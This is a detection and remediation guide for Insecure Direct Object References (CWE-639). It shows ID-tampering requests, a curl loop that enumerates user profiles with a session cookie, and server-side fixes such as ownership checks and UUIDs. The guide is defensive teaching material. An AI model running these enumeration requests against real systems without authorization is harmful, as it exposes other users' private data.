# Insecure Direct Object References (IDOR) — CWE-639 Detection & Remediation Guide

## What Is IDOR?
IDOR occurs when an application uses user-supplied input to access objects directly (database records, files) without verifying authorization. Attacker simply changes an ID to access another user's data.

## OWASP Classification
- **OWASP Top 10**: A01:2021 — Broken Access Control
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284
- **CVSS typical range**: 4.3–7.5 (Medium to High)

## Exploitation Techniques

### Horizontal IDOR (Same Privilege Level)
Access other users' data by changing IDs:
```
# Original request (your profile)
GET /api/users/123/profile

# Attack (someone else's profile)
GET /api/users/124/profile
GET /api/users/125/profile
```

### Vertical IDOR (Privilege Escalation)
Access admin resources as a regular user:
```
# User dashboard
GET /api/users/123/dashboard

# Admin dashboard (if no auth check)
GET /api/admin/dashboard
GET /api/users/1/dashboard     → admin is often user ID 1
```

### Common IDOR Locations
```
# URL path parameters
GET /orders/1001          → /orders/1002
GET /invoices/INV-001     → /invoices/INV-002
GET /files/download/5     → /files/download/6

# Query parameters
GET /profile?user_id=123  → ?user_id=124
GET /report?id=500        → ?id=501

# POST body
POST /api/update  {"user_id": 123}  → {"user_id": 124}

# HTTP headers
Cookie: user=123  → Cookie: user=124

# File references
GET /download?file=report_123.pdf → ?file=report_124.pdf
```

### Automated IDOR Testing
```
# Burp Intruder: capture request with ID, set as payload position
# Use sequential numbers: 1, 2, 3, ... 1000
# Compare response sizes — different size = different user's data

# Using curl in a loop
for i in $(seq 1 100); do
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    "http://target/api/users/$i/profile" -H "Cookie: session=YOUR_SESSION"
  echo " → user $i"
done
```

### DVWA Insecure CAPTCHA / Auth Bypass
- DVWA doesn't have a dedicated IDOR page, but the concepts apply to:
  - Changing `id` parameters in SQLi pages
  - Accessing other users' session data
  - File inclusion (`/vulnerabilities/fi/`) — path traversal is a form of object reference manipulation

## Remediation

### Server-Side Authorization (Primary Defense)
```python
@app.route('/api/orders/<order_id>')
@login_required
def get_order(order_id):
    order = db.orders.find_one({"id": order_id})
    if order["user_id"] != current_user.id:
        abort(403)  # Forbidden
    return order
```

### Use UUIDs Instead of Sequential IDs
```python
import uuid
user_id = str(uuid.uuid4())  # "f47ac10b-58cc-4372-a567-0e02b2c3d479"
# Much harder to guess than user_id=123
```

### Indirect Object References
Map real IDs to per-session random tokens so users never see actual database IDs.

## ZAP Detection
- ZAP's active scanner manipulates numeric and string parameters to detect unauthorized access
- Manual testing with ZAP's Fuzzer is often needed for thorough IDOR testing
